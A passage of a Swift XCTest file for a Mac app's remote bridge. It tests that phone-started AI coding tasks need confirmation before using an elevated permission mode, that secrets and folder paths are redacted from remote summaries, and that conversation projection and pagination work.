        XCTAssertTrue(RemoteApprovalPolicy.leavesStandingRule(.codex(.mcpElicitation(action: .accept, meta: .object(["persist": .string("always")])))))
        XCTAssertFalse(RemoteApprovalPolicy.leavesStandingRule(.codex(.mcpElicitation(action: .accept, meta: .object(["persist": .string("session")])))))
        XCTAssertTrue(RemoteApprovalPolicy.leavesStandingRule(.codex(.command(.acceptWithExecpolicyAmendment(["swift", "test"])))))
        XCTAssertFalse(RemoteApprovalPolicy.leavesStandingRule(.codex(.command(.acceptForSession))))
        XCTAssertEqual(kept.moreOnMac, true)
        XCTAssertEqual(kept.macNote, L10n.format("Only on the Mac: %@",
                                                 "Always allow in this project (saved to .claude/settings.local.json)"))
    }

    func testANewTaskFromThePhoneOffersTheNewTaskScreensChoicesButNotThoseTheMacConfirms() {
        let options = ComposerSessionOptionsProjection.newTask(harness: .claudeCode, choice: nil, catalogs: HarnessModelCatalogStore(),
                                                               connection: nil, workspaceURL: nil)
        let settings = AppModelRemoteBridge.settings(options)
        let permission = settings.first { $0.id == ClaudeLaunchOption.permissionMode }
        XCTAssertEqual(permission?.value, ClaudePermissionMode.manual)
        XCTAssertTrue(permission?.choices.contains { $0.value == ClaudePermissionMode.plan } == true)
        XCTAssertFalse(permission?.choices.contains { $0.value == ClaudePermissionMode.bypassPermissions } == true)
        XCTAssertTrue(ClaudePermissionMode.selectable.contains(ClaudePermissionMode.bypassPermissions),
                      "The Mac's own menu still offers it, after asking")
        let remote = AppModelRemoteBridge.taskSettings(options)
        XCTAssertNotNil(remote.first { $0.role == "permission" }?.choices.first {
            $0.value == ClaudePermissionMode.bypassPermissions
        }?.confirm)
        XCTAssertFalse(AppModelRemoteBridge.newTaskRequiresConfirmation(options))
        var elevated = options
        elevated.permission?.selector?.currentValue = ClaudePermissionMode.bypassPermissions
        XCTAssertTrue(AppModelRemoteBridge.newTaskRequiresConfirmation(elevated),
                      "An inherited elevated choice also needs confirmation on the client")
    }

    func testAnotherAgentIsOfferedWhenTheChosenOneIsGone() throws {
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteNewTaskHarness")))
        let model = AppModel(store: SessionStore(sessions: [], repository: InMemorySessionRepository(sessions: [])),
            runtimeSelections: RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, loadsPersistedSelections: false),
            preferences: defaults, restoresIndexOnLaunch: false)
        model.composerDrafts.home.harness = .claudeCode
        XCTAssertNil(AppModelRemoteBridge.newTaskHarness(in: model))
        model.runtimeSelections.select(URL(filePath: "/usr/bin/true"), for: .codex)
        XCTAssertEqual(AppModelRemoteBridge.newTaskHarness(in: model), .codex)
        model.runtimeSelections.select(URL(filePath: "/usr/bin/true"), for: .claudeCode)
        XCTAssertEqual(AppModelRemoteBridge.newTaskHarness(in: model), .claudeCode)
        model.composerDrafts.home.harness = nil
        XCTAssertNotNil(AppModelRemoteBridge.newTaskHarness(in: model))
    }

    func testNewTaskComposerChecksConfirmationAndKeepsTheHostsChoices() async throws {
        let root = FileManager.default.temporaryDirectory.appending(path: "remote-new-task-\(UUID())")
        defer { try? FileManager.default.removeItem(at: root) }
        let model = try Self.model(sessions: [], transcripts: [:], modelCatalogs: HarnessModelCatalogStore(
            locations: HarnessModelSettingsLocations(claudeConfigDirectory: root, codexHome: root.appending(path: "codex"),
                                                     codexYardletHome: root.appending(path: "other")), environment: [:]))
        model.connections.usesFixtureSnapshots = true
        model.runtimeSelections.select(URL(filePath: "/usr/bin/true"), for: .claudeCode)
        let bridge = AppModelRemoteBridge(model: model)
        model.composerDrafts.home.modelChoices[.claudeCode] = NewTaskModelChoice(
            model: nil, permissionMode: ClaudePermissionMode.bypassPermissions)
        let beforeSelection = model.connections.selection
        let beforeChoice = model.composerDrafts.home.modelChoices[.claudeCode]
        let accountID = AccountChoice.nativeID(for: .claudeCode)
        let options = try await bridge.newTaskComposerOptions(projectID: RemoteTaskProjection.chatsProjectID,
            harness: HarnessKind.claudeCode.rawValue, settings: [:], accountID: accountID).get()
        XCTAssertTrue(options.accounts?.contains { $0.id == accountID && $0.current == true } == true)
        XCTAssertNil(options.accountLine, "A specific account has no automatic-assignment explanation")
        let automatic = try await bridge.newTaskComposerOptions(projectID: RemoteTaskProjection.chatsProjectID,
            harness: HarnessKind.claudeCode.rawValue, settings: [:], accountID: "automatic").get()
        let assignment = try XCTUnwrap(model.automaticStart(harness: .claudeCode, model: nil, now: Date())).assignment
        XCTAssertEqual(automatic.accountLine, assignment.accountName + " · " + assignment.reasonLine())
        XCTAssertNotNil(options.settings.first { $0.role == "permission" }?.choices.first {
            $0.value == ClaudePermissionMode.bypassPermissions
        }?.confirm)
        let refusal = await bridge.createTask(RemoteTaskStart(projectID: RemoteTaskProjection.chatsProjectID,
            text: "Run", harness: HarnessKind.claudeCode.rawValue,
            settings: [ClaudeLaunchOption.permissionMode: ClaudePermissionMode.bypassPermissions], accountID: accountID))
        guard case let .failure(error) = refusal else { return XCTFail("Unconfirmed elevation must not start a task") }
        XCTAssertEqual(error.code, .notAllowed)
        XCTAssertEqual(error.reason, .confirmation)
        XCTAssertEqual(error.setting, ClaudeLaunchOption.permissionMode)
        XCTAssertEqual(options.settings.first { $0.role == "permission" }?.value, ClaudePermissionMode.bypassPermissions)
        let phone = try await bridge.newTaskOptions(projectID: RemoteTaskProjection.chatsProjectID,
                                                    harness: HarnessKind.claudeCode.rawValue, settings: [:]).get()
        let phonePermission = try XCTUnwrap(phone.settings.first { $0.id == ClaudeLaunchOption.permissionMode })
        XCTAssertEqual(phonePermission.value, ClaudePermissionMode.manual)
        XCTAssertTrue(phonePermission.choices.contains { $0.value == phonePermission.value })
        let unnamed = await bridge.createTask(RemoteTaskStart(projectID: RemoteTaskProjection.chatsProjectID,
            text: "Run", harness: HarnessKind.claudeCode.rawValue, worktree: true))
        guard case let .failure(later) = unnamed else { return XCTFail("A worktree in Chats is refused") }
        XCTAssertEqual(later.reason, .worktree)
        try FileManager.default.createDirectory(at: root.appending(path: "codex"), withIntermediateDirectories: true)
        try Data(#"model = "gpt-next""#.utf8).write(to: root.appending(path: "codex/config.toml"))
        model.runtimeSelections.select(URL(filePath: "/usr/bin/true"), for: .codex)
        model.modelCatalogs.recordCodex([CodexModelOption(id: "gpt-test", model: "gpt-test", displayName: "GPT-Test",
            defaultReasoningEffort: "low", supportedReasoningEfforts: ["low", "high"], isDefault: true,
            serviceTiers: [CodexServiceTier(id: "priority", name: "Fast", description: "")])], for: nil)
        let codex = try await bridge.newTaskComposerOptions(projectID: RemoteTaskProjection.chatsProjectID,
            harness: HarnessKind.codex.rawValue, settings: [:], accountID: nil).get()
        XCTAssertEqual(codex.settings.first { $0.role == "model" }?.value, "gpt-next")
        let shown = Dictionary(uniqueKeysWithValues: codex.settings.map { ($0.id, $0.value) })
        let everySetting = await bridge.createTask(RemoteTaskStart(projectID: RemoteTaskProjection.chatsProjectID,
            text: "Run", harness: HarnessKind.codex.rawValue, settings: shown, worktree: true))
        guard case let .failure(past) = everySetting else { return XCTFail("A worktree in Chats is refused") }
        XCTAssertEqual(past.reason, .worktree, "Each setting the composer showed is one the Mac takes")
        let listed = try await bridge.newTaskComposerOptions(projectID: RemoteTaskProjection.chatsProjectID,
            harness: HarnessKind.codex.rawValue, settings: ["model": "gpt-test"], accountID: nil).get()
        XCTAssertTrue(listed.settings.contains { $0.role == "speed" })
        let fast = await bridge.createTask(RemoteTaskStart(projectID: RemoteTaskProjection.chatsProjectID,
            text: "Run", harness: HarnessKind.codex.rawValue,
            settings: Dictionary(uniqueKeysWithValues: listed.settings.map { ($0.id, $0.value) }), worktree: true))
        guard case let .failure(speed) = fast else { return XCTFail("A worktree in Chats is refused") }
        XCTAssertEqual(speed.reason, .worktree)
        XCTAssertEqual(model.connections.selection, beforeSelection)
        XCTAssertEqual(model.composerDrafts.home.modelChoices[.claudeCode], beforeChoice)
        XCTAssertTrue(model.store.sessions.isEmpty)
        await model.shutdown()
    }

    func testASuggestionsOptionsReadItsChipAndStartPassesTheNewTaskChecks() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-suggestion-\(UUID())", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let source = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                   title: "Fix the footer links", status: .completed,
                                   providerOptions: [ClaudeLaunchOption.permissionMode: ClaudePermissionMode.bypassPermissions])
        let chip = "task_00000001"
        let entries = [
            TranscriptEntry(content: .user(text: "Find the footer links that 404")),
            TranscriptEntry(content: .activity(HarnessActivity(
                id: "toolu_spawn", kind: "mcp__yardlet__spawn_task", title: "mcp__yardlet__spawn_task",
                input: #"{"title":"Add a link checker to CI","prompt":"Add a CI job that checks every footer link."}"#,
                output: TaskSuggestionToolCatalog.notedResult(taskID: chip)), state: .completed))
        ]
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeTests.suggestion")))
        let model = AppModel(
            store: SessionStore(sessions: [source], repository: InMemorySessionRepository(sessions: [source])),
            runtimeSelections: RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, loadsPersistedSelections: false),
            registry: HarnessRegistry { kind, _ in FakeHarnessAdapter(kind: kind) },
            initialTranscripts: [source.id: entries], restoresIndexOnLaunch: false)
        model.connections.usesFixtureSnapshots = true
        let bridge = AppModelRemoteBridge(model: model)
        XCTAssertTrue(bridge.snapshot().suggestionOptions)
        let taskID = source.id.uuidString

        let phone = try await bridge.suggestionOptions(taskID: taskID, suggestionID: chip, harness: nil, settings: [:],
                                                       projectID: nil, accountID: nil, composer: false).get()
        XCTAssertEqual(phone.harness.harness, HarnessKind.claudeCode.rawValue)
        let phonePermission = try XCTUnwrap(phone.settings.first { $0.id == ClaudeLaunchOption.permissionMode })
        XCTAssertEqual(phonePermission.value, ClaudePermissionMode.manual)
        XCTAssertFalse(phonePermission.choices.contains { $0.value == ClaudePermissionMode.bypassPermissions })
        XCTAssertNil(phone.worktree, "A folder outside Git has no worktree to choose")
        let desktop = try await bridge.suggestionOptions(taskID: taskID, suggestionID: chip, harness: nil, settings: [:],
                                                         projectID: nil, accountID: nil, composer: true).get()
        let permission = try XCTUnwrap(desktop.settings.first { $0.role == "permission" })
        XCTAssertEqual(permission.value, ClaudePermissionMode.bypassPermissions)
        XCTAssertNotNil(permission.choices.first { $0.value == permission.value }?.confirm)
        XCTAssertNil(model.taskSuggestions.choice(of: chip, in: source.id), "Reading changes nothing")

        let named = await bridge.startSuggestion(taskID: taskID, suggestionID: chip, with: RemoteSuggestionStart(
            settings: [ClaudeLaunchOption.permissionMode: ClaudePermissionMode.bypassPermissions]))
        XCTAssertEqual(named?.reason, .confirmation)
        XCTAssertEqual(named?.setting, ClaudeLaunchOption.permissionMode)
        let codex = await bridge.startSuggestion(taskID: taskID, suggestionID: chip,
                                                 with: RemoteSuggestionStart(harness: HarnessKind.codex.rawValue))
        XCTAssertEqual(codex?.reason, .harness)
        let worktree = await bridge.startSuggestion(taskID: taskID, suggestionID: chip, with: RemoteSuggestionStart(worktree: true))
        XCTAssertEqual(worktree?.reason, .worktree)
        XCTAssertNil(model.taskSuggestions.choice(of: chip, in: source.id))
        XCTAssertNil(model.taskSuggestions.progress(of: chip, in: source.id))

        let bypass = [ClaudeLaunchOption.permissionMode: ClaudePermissionMode.bypassPermissions]
        let confirmed = await bridge.startSuggestion(taskID: taskID, suggestionID: chip,
                                                     with: RemoteSuggestionStart(settings: bypass, confirmed: true))
        XCTAssertNil(confirmed)
        XCTAssertEqual(model.taskSuggestions.choice(of: chip, in: source.id)?.providerOptions[ClaudeLaunchOption.permissionMode],
                       ClaudePermissionMode.bypassPermissions)
        try await waitUntil { if case .failed? = model.taskSuggestions.progress(of: chip, in: source.id) { true } else { false } }
        let unconfirmed = await bridge.startSuggestion(taskID: taskID, suggestionID: chip, with: RemoteSuggestionStart(worktree: false))
        XCTAssertNil(unconfirmed)
        XCTAssertNil(model.taskSuggestions.choice(of: chip, in: source.id)?.providerOptions[ClaudeLaunchOption.permissionMode])
        XCTAssertEqual(model.store.sessions.map(\.id), [source.id], "Nothing started")
        await model.shutdown()
    }

    func testNewTaskOptionsReadTheSameDefaultsAndAccountLabelAsTheLocalComposer() async throws {
        let root = FileManager.default.temporaryDirectory.appending(path: "remote-home-defaults-\(UUID())")
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: root) }
        try Data(#"{"model":"fable","effortLevel":"xhigh"}"#.utf8).write(to: root.appending(path: "settings.json"))
        let catalogs = HarnessModelCatalogStore(locations: HarnessModelSettingsLocations(
            claudeConfigDirectory: root, codexHome: root.appending(path: "codex"),
            codexYardletHome: root.appending(path: "other")), environment: [:])
        catalogs.recordClaude(ModelVisibilityFixtures.claudeModels, for: nil)
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteHomeDefaults")))
        let runtimes = RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, loadsPersistedSelections: false)
        runtimes.select(URL(filePath: "/usr/bin/true"), for: .claudeCode)
        let connections = ProviderConnectionStore()
        connections.usesFixtureSnapshots = true
        let checkedAt = Date(timeIntervalSince1970: 1_800_000_000)
        let resetsAt = checkedAt.addingTimeInterval(3_600)
        connections.publishDefaults([HarnessAccountSnapshot(id: HarnessKind.claudeCode.rawValue, harness: .claudeCode,
            providerID: nil, state: .signedIn, accountLabel: "Current connection", detail: "", credentialOwner: "Claude Code",
            checkedAt: checkedAt, usage: [AccountUsageMetric(id: "five-hour", label: "5-hour limit", usedFraction: 0.42,
                detail: "", resetsAt: resetsAt, evidence: .exactQuota)],
            canLogin: false, canLogout: false)])
        let model = AppModel(store: SessionStore(sessions: [], repository: InMemorySessionRepository()),
            runtimeSelections: runtimes, connections: connections, modelCatalogs: catalogs, restoresIndexOnLaunch: false)
        model.composerDrafts.home.harness = .claudeCode
        XCTAssertNil(catalogs.defaults(for: .claudeCode, connection: nil, workspaceURL: nil))
        let reply = try await AppModelRemoteBridge(model: model).newTaskComposerOptions(
            projectID: RemoteTaskProjection.chatsProjectID, harness: "claude-code", settings: [:], accountID: nil).get()
        let localOptions = ComposerSessionOptionsProjection.newTask(harness: .claudeCode, choice: nil,
            catalogs: catalogs, connection: nil, workspaceURL: nil)
        XCTAssertEqual(reply.settings, AppModelRemoteBridge.taskSettings(localOptions))
        XCTAssertEqual(reply.settings.first { $0.role == "model" }?.value, "fable")
        XCTAssertEqual(reply.settings.first { $0.role == "effort" }?.value, "xhigh")
        XCTAssertEqual(localOptions.model?.menu.title, "Fable · " + L10n.string("Extra high"))
        let localAccount = try XCTUnwrap(connections.choices(for: [.claudeCode]).first)
        XCTAssertEqual(reply.accounts?.first { $0.current == true }?.name, ProviderConnectionDisplay(choice: localAccount).title)
        XCTAssertEqual(reply.accounts?.first { $0.current == true }?.name, "Current connection")
        let current = try XCTUnwrap(reply.accounts?.first { $0.current == true })
        XCTAssertEqual(current.usage, [RemoteAccount.Usage(label: "5-hour limit", usedPercent: 42,
            resetsAt: RemoteJSON.milliseconds(resetsAt), detail: "", evidence: UsageEvidenceKind.exactQuota.rawValue)])
        XCTAssertEqual(current.state, .signedIn)
        XCTAssertEqual(current.checkedAt, RemoteJSON.milliseconds(checkedAt))
        let remoteOptions = RemoteTaskSettingsProjection.options(reply.settings, task: RemoteTask(id: "", title: "",
            harness: "claude-code", harnessName: "Claude Code", projectId: nil, attention: .idle, lastActivityAt: 0))
        XCTAssertEqual(remoteOptions.model?.menu.title, localOptions.model?.menu.title)
        await model.shutdown()
    }

    func testAPhonesFormValuesAreTheFormsOwnOrRefused() {
        let form = CodexMCPElicitationForm(fields: [
            .init(id: "count", title: "Count", description: nil, isRequired: true,
                  kind: .number(isInteger: true, minimum: nil, maximum: nil), defaultValue: nil),
            .init(id: "private", title: "Private", description: nil, isRequired: false, kind: .boolean, defaultValue: .flag(true))
        ])
        XCTAssertEqual(try? AppModelRemoteBridge.fieldValues(["count": .number(3), "private": .flag(false)], for: form).get(),
                       ["count": .text("3"), "private": .flag(false)])
        let huge = try? AppModelRemoteBridge.fieldValues(["count": .number(1e20)], for: form).get()
        XCTAssertNotNil(huge.flatMap { form.issue(of: form.fields[0], in: $0) })
        XCTAssertNil(try? AppModelRemoteBridge.fieldValues(["private": .text("false")], for: form).get())
        XCTAssertNil(try? AppModelRemoteBridge.fieldValues(["other": .flag(true)], for: form).get())
    }

    func testTheCodexTimelineFixtureProjectsWithUniqueIDsAndCappedText() throws {
        let state = ConversationFixtures.codexTimeline()
        let presentation = CodexConversationProjection.presentation(state, workspaceURL: ConversationFixtures.workspace,
                                                                   historySelection: nil)
        let conversation = RemoteConversationProjection.conversation(presentation, workspaceURL: ConversationFixtures.workspace)
        XCTAssertEqual(conversation.turns.map(\.id), presentation.turns.map(\.id))
        let items = conversation.turns.flatMap(\.items)
        XCTAssertEqual(Set(items.map(\.id)).count, items.count)
        XCTAssertEqual(items.filter { $0.kind == .turn }.count, presentation.turns.count)
        for turn in conversation.turns {
            let header = try XCTUnwrap(turn.items.first { $0.kind == .turn })
            XCTAssertEqual(header.workCount, turn.items.filter { $0.inWork == true }.count)
            XCTAssertTrue(turn.items.allSatisfy { $0.turnId == turn.id })
        }
        XCTAssertTrue(items.allSatisfy { ($0.title?.count ?? 0) <= RemoteText.titleLimit })
        XCTAssertTrue(items.allSatisfy { ($0.detail?.count ?? 0) <= RemoteText.requestDetailLimit })
        XCTAssertTrue(items.contains { $0.kind == .activity && $0.activity == "command" })
        for request in presentation.turns.flatMap(\.requests) where request.state == .pending {
            let item = try XCTUnwrap(items.first { $0.id == "req:\(request.id)" })
            let allowOnce: ConversationRequestRoute? = if case let .codexServerRequest(server) = request.source {
                NotificationApprovalProjection.allowOnce(for: server)
            } else { nil }
            XCTAssertEqual(item.options?.contains("allowOnce"), allowOnce != nil, request.id)
            let sessionAllows: [ConversationRequestRoute] = [.codex(.command(.acceptForSession)),
                                                            .codex(.fileChange(.acceptForSession)),
                                                            .codex(.legacyReview(.approvedForSession))]
            XCTAssertEqual(item.options?.contains("allowForSession"),
                           request.responses.contains { sessionAllows.contains($0.route) }, request.id)
        }
        XCTAssertTrue(items.contains { $0.options?.contains("allowForSession") == true },
                      "The fixture's command approval offers Allow for session")
    }

    func testEveryFixtureConversationProjects() throws {
        for harness in HarnessCatalog.builtIns.map(\.id) where harness != .codex {
            let entries = try ConversationFixtures.completedTranscript(for: harness)
            let presentation = TranscriptConversationProjection.presentation(
                from: entries, harness: harness, status: .completed, latestTurnIsComplete: true)
            let conversation = RemoteConversationProjection.conversation(presentation, workspaceURL: ConversationFixtures.workspace)
            let items = conversation.turns.flatMap(\.items)
            XCTAssertEqual(Set(items.map(\.id)).count, items.count, "\(harness)")
            XCTAssertTrue(items.contains { $0.kind == .assistant && $0.role == "answer" }, "\(harness)")
        }
    }

    func testLongTextIsCut() throws {
        let presentation = TranscriptConversationProjection.presentation(
            from: [TranscriptEntry(content: .user(text: "Write a lot")),
                   TranscriptEntry(content: .assistant(text: String(repeating: "word ", count: 10_000), isStreaming: true))],
            harness: .claudeCode, status: .running, latestTurnIsComplete: false)
        let answer = try XCTUnwrap(RemoteConversationProjection.conversation(presentation, workspaceURL: nil)
            .turns.last?.items.first { $0.kind == .assistant })
        XCTAssertEqual(answer.text?.count, RemoteText.assistantLimit)
        XCTAssertEqual(answer.truncated, true)
        XCTAssertEqual(answer.streaming, true)
    }

    func testMessagesThePersonDidNotSendSayWhoSentThemInEitherDetail() throws {
        let quote = String(repeating: "Check the small phones too. ", count: 1_000)
        let fromParent = TaskMessage(senderID: UUID().uuidString, senderName: "Fix the footer links",
                                     body: "Check the footer at 320 pt as well.", relation: .parent,
                                     quotes: [.init(text: quote, sentAt: "2026-11-03T09:12:00+09:00")])
        let entries = [
            TranscriptEntry(content: .user(text: "Check the footer at 375 pt")),
            TranscriptEntry(content: .assistant(text: "It wraps cleanly.", isStreaming: false)),
            TranscriptEntry(content: .user(text: fromParent.text(in: .yardlet))),
            TranscriptEntry(content: .assistant(text: "Two links wrap.", isStreaming: false)),
            TranscriptEntry(content: .user(text: "<task-notification>\n<task-id>b1</task-id>\n<status>completed</status>\n"
                + "<summary>Background command \"Run the visual tests\" completed (exit code 0)</summary>\n</task-notification>")),
            TranscriptEntry(content: .assistant(text: "The visual tests passed.", isStreaming: false)),
            TranscriptEntry(content: .user(text: "Check the footer links again."), origin: .scheduled),
            TranscriptEntry(content: .assistant(text: "Every link answers.", isStreaming: false))
        ]
        let presentation = TranscriptConversationProjection.presentation(
            from: entries, harness: .claudeCode, status: .completed, latestTurnIsComplete: true)
        let standard = RemoteConversationProjection.conversation(presentation, workspaceURL: nil)
        let full = RemoteConversationProjection.conversation(presentation, workspaceURL: nil) {
            RemoteConversationProjection.turn($0, harness: .claudeCode, workspaceURL: nil, full: .init())
        }
        for (conversation, isFull) in [(standard, false), (full, true)] {
            let sent = conversation.turns.flatMap(\.items).filter { $0.kind == .user }
            XCTAssertEqual(sent.map(\.text), ["Check the footer at 375 pt", "Check the footer at 320 pt as well.",
                                              "Background command \"Run the visual tests\" completed (exit code 0)",
                                              "Check the footer links again."])
            XCTAssertNil(sent[0].sender)
            XCTAssertEqual(sent[1].sender?.kind, "task")
            XCTAssertEqual(sent[1].sender?.name, "Fix the footer links")
            XCTAssertEqual(sent[1].sender?.relation, "parent")
            XCTAssertEqual(sent[1].sender?.taskId, fromParent.senderID)
            let quoted = try XCTUnwrap(sent[1].sender?.quotes?.first?.text.count)
            if isFull { XCTAssertGreaterThan(quoted, RemoteText.userLimit) } else { XCTAssertEqual(quoted, RemoteText.userLimit) }
            XCTAssertEqual(sent[1].sender?.quotes?.first?.sentAt, "2026-11-03T09:12:00+09:00")
            XCTAssertEqual(sent[2].sender, RemoteSender(kind: "backgroundTask", status: "completed"))
            XCTAssertEqual(sent[3].scheduled, true)
            XCTAssertEqual(sent[3].sender, RemoteSender(kind: "claudeSchedule"))
        }
        let window = RemoteConversationModel(taskID: "T", harness: .claudeCode, hostName: "Mac Studio")
        window.load(standard.turns.flatMap(\.items), cursor: nil, hasOlder: false)
        let drawn = window.presentation.turns.flatMap(\.prompt)
        XCTAssertEqual(drawn.compactMap(\.taskMessage?.senderID), [fromParent.senderID])
        XCTAssertEqual(drawn.compactMap(\.backgroundTaskNotice?.status), ["completed"])
    }

    func testAFullConversationProjectsOnlyTheTurnsAChangeTouches() async throws {
        let session = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-full", directoryHint: .isDirectory),
                                    runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Long", status: .running)
        var entries: [TranscriptEntry] = []
        for turn in 0..<300 {
            let images = turn >= 297 ? [TranscriptImageAttachment(url: URL(filePath: "/tmp/remote-full/picture-\(turn).png"))] : nil
            entries.append(TranscriptEntry(content: .user(text: "Message \(turn)", images: images)))
            entries.append(TranscriptEntry(content: .assistant(text: "Done \(turn)", isStreaming: false)))
        }
        let model = try Self.model(sessions: [session], transcripts: [session.id: entries])
        final class Count: @unchecked Sendable {
            private let lock = NSLock()
            private var count = 0
            var value: Int { lock.withLock { count } }
            func add() { lock.withLock { count += 1 } }
        }
        let made = Count(), changes = Count()
        let bridge = AppModelRemoteBridge(model: model) { url, _ in
            made.add()
            return Data(url.lastPathComponent.utf8)
        }
        bridge.setChangeHandler { change in if case .conversation = change { changes.add() } }
        let taskID = session.id.uuidString
        let first = try XCTUnwrap(bridge.conversation(of: taskID, detail: .full))
        XCTAssertEqual(bridge.projectedTurnCount, 300)
        XCTAssertTrue(first.turns.allSatisfy { $0.items.first?.images == nil })
        try await waitUntil { made.value == 3 && changes.value >= 3 }
        bridge.setWatchedTasks([taskID])
        let previewed = try XCTUnwrap(bridge.conversation(of: taskID, detail: .full))
        XCTAssertEqual(bridge.projectedTurnCount, 303)
        XCTAssertEqual(previewed.turns.suffix(3).map { $0.items.first?.images?.first?.data },
                       (297..<300).map { Data("picture-\($0).png".utf8) })
        XCTAssertEqual(previewed.turns.suffix(3).map { $0.items.first?.imageCount }, [1, 1, 1])

        let basic = try XCTUnwrap(bridge.conversation(of: taskID))
        _ = await bridge.taskRail(taskID: taskID)
        XCTAssertEqual(bridge.projectedTurnCount, 603)
        XCTAssertNil(basic.turns.last?.items.first?.images)
        for index in 1...20 {
            let before = changes.value
            var streamed = entries
            streamed[streamed.count - 1].content = .assistant(text: "Done 299" + String(repeating: " word", count: index),
                                                             isStreaming: true)
            model.transcripts[session.id] = streamed
            try await waitUntil { changes.value > before }
            _ = bridge.conversation(of: taskID, detail: .full)
            _ = bridge.conversation(of: taskID)
            _ = await bridge.taskRail(taskID: taskID)
        }
        XCTAssertEqual(bridge.projectedTurnCount, 643)
        XCTAssertEqual(made.value, 3)
    }

    func testAPageProjectsOnlyItsTurnsAndIsTheSameAsAPageOfTheWholeConversation() async throws {
        let session = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-page", directoryHint: .isDirectory),
                                    runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Long", status: .completed)
        let entries = (0..<300).flatMap { turn in
            [TranscriptEntry(content: .user(text: "Message \(turn)")),
             TranscriptEntry(content: .assistant(text: "Done \(turn)", isStreaming: false))]
        }
        let model = try Self.model(sessions: [session], transcripts: [session.id: entries])
        let taskID = session.id.uuidString
        let all = try XCTUnwrap(AppModelRemoteBridge(model: model).conversation(of: taskID, detail: .full))
        let bridge = AppModelRemoteBridge(model: model)
        var whole = RemoteConversationWindow(), page = RemoteConversationWindow()
        func reached(_ reach: RemoteConversationReach) -> RemoteConversation? {
            bridge.conversation(of: taskID, detail: .full, reach: reach)
        }
        let newest = try XCTUnwrap(reached(.init()))
        let opened = page.open(newest), expected = whole.open(all)
        XCTAssertEqual(opened, expected)
        XCTAssertEqual(bridge.projectedTurnCount, 10)
        let start = try XCTUnwrap(page.startTurnID)
        let older = try XCTUnwrap(reached(.init(olderThan: start)))
        let cursor = RemoteConversationWindow.cursor(for: start)
        let before = page.older(cursor, in: older), expectedBefore = whole.older(cursor, in: all)
        XCTAssertEqual(before, expectedBefore)
        XCTAssertEqual(bridge.projectedTurnCount, 20)
        await model.shutdown()
    }

    func testTheSnapshotIsTheSidebarsTasksWithItsAttention() async throws {
        let folder = URL(filePath: "/tmp/remote-bridge-fixture", directoryHint: .isDirectory)
        let waiting = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                    title: "Approve", status: .waitingForApproval, updatedAt: Date(timeIntervalSince1970: 300))
        let unread = SessionRecord(harness: .codex, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/codex"),
                                   title: "Done", status: .completed, updatedAt: Date(timeIntervalSince1970: 200),
                                   hasUnreadUpdate: true, completionState: .completed)
        let child = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                  title: "Child", updatedAt: Date(timeIntervalSince1970: 100), parentTaskID: unread.id)
        let permission = PermissionRequest(id: "bash-9", title: "Bash", detail: nil,
                                           command: "curl -H 'Authorization: Bearer sk-live-9f8e7d6c' https://example.test")
        let queued = QueuedFollowUp(draft: CodexComposerDraft(inputs: [.text("Then update the changelog")]))
        let model = try Self.model(sessions: [waiting, unread, child], transcripts: [
            waiting.id: [TranscriptEntry(content: .user(text: "Go")), TranscriptEntry(content: .permission(permission, state: .pending))],
            unread.id: [TranscriptEntry(createdAt: Date(timeIntervalSince1970: 180), content: .user(text: "Check the update")),
                        TranscriptEntry(content: .assistant(text: "The update is ready.", isStreaming: false))]
        ], queues: [waiting.id: [queued]])
        let bridge = AppModelRemoteBridge(model: model)
        let snapshot = bridge.snapshot()
        XCTAssertEqual(snapshot.tasks.map(\.title), ["Approve", "Done", "Child"])
        XCTAssertEqual(snapshot.tasks[1].answerLine, "The update is ready.")
        XCTAssertEqual(snapshot.tasks[1].latestTurnStartedAt, 180_000)
        XCTAssertEqual(snapshot.tasks[1].completed, true)
        XCTAssertEqual(snapshot.tasks[0].completed, false)
        XCTAssertEqual(snapshot.tasks.map(\.attention), [.waiting, .unread, .idle])
        XCTAssertEqual(snapshot.tasks.map(\.indicator), [.awaitingApproval, .unread, nil])
        XCTAssertEqual(snapshot.tasks[0].pendingRequest, .approval)
        XCTAssertEqual(snapshot.tasks[0].running, true)
        XCTAssertEqual(snapshot.tasks[2].parentTaskId, unread.id.uuidString)
        XCTAssertEqual(snapshot.newestRequestIDs[waiting.id.uuidString], "bash-9")
        let summary = try XCTUnwrap(snapshot.requestSummaries[waiting.id.uuidString])
        XCTAssertTrue(summary.hasPrefix("Bash: curl"), summary)
        XCTAssertFalse(summary.contains("sk-live-9f8e7d6c"), "A secret never reaches a lock screen")
        XCTAssertEqual(snapshot.projects.count, 1)
        XCTAssertFalse(RemoteJSON.string(snapshot.projects).contains("/tmp"), "No folder paths leave the Mac")
        XCTAssertEqual(snapshot.tasks.filter { $0.attention == .waiting || $0.attention == .unread }.count,
                       model.attentionBadgeCount)

        let signals = SignalRecorder()
        bridge.setChangeHandler { change in signals.record(change) }
        let conversation = try XCTUnwrap(bridge.conversation(of: waiting.id.uuidString))
        let lastItems = try XCTUnwrap(conversation.turns.last?.items)
        XCTAssertEqual(lastItems.dropLast().last?.options, ["allowOnce", "deny"])
        XCTAssertEqual(lastItems.last?.id, "queued:\(queued.id.uuidString)")
        XCTAssertEqual(lastItems.last?.queued, true)
        XCTAssertEqual(lastItems.last?.text, "Then update the changelog")
